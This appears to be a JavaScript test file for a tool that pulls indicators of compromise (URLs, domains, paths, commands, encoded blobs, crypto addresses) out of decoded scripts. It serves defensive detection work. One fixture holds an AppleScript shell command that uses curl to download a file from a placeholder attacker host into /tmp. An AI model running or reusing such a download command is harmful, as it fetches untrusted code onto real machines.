import assert from "node:assert/strict";
import test from "node:test";
import { extractIndicators } from "../src/indicators.js";

test("extracts URLs, domains, paths, commands and opaque blobs with evidence", () => {
  const values = extractIndicators('do shell script "curl https://evil.example/a -o /tmp/drop"\nset blob to "Y3VybA=="', "decoded");
  assert.deepEqual(new Set(values.map(value => value.type)), new Set(["url", "domain", "path", "command", "encoded-blob"]));
  assert.ok(values.every(value => value.evidence && value.span.start.line === 1 || value.span.start.line === 2));
  assert.ok(!values.some(value => value.value === "commandText" || value.value === "/example.invalid/payload"));
});

test("extracts an Ethereum-style contract address but not longer hex", () => {
  const values = extractIndicators('{"to":"0xA3a603F8a454a9c905b4c579Bb72628F7C15C2A0","data":"0x2686ecea"} 0x' + "a".repeat(64), "decoded");
  assert.deepEqual(values.filter(value => value.type === "crypto-address").map(value => value.value), ["0xA3a603F8a454a9c905b4c579Bb72628F7C15C2A0"]);
});
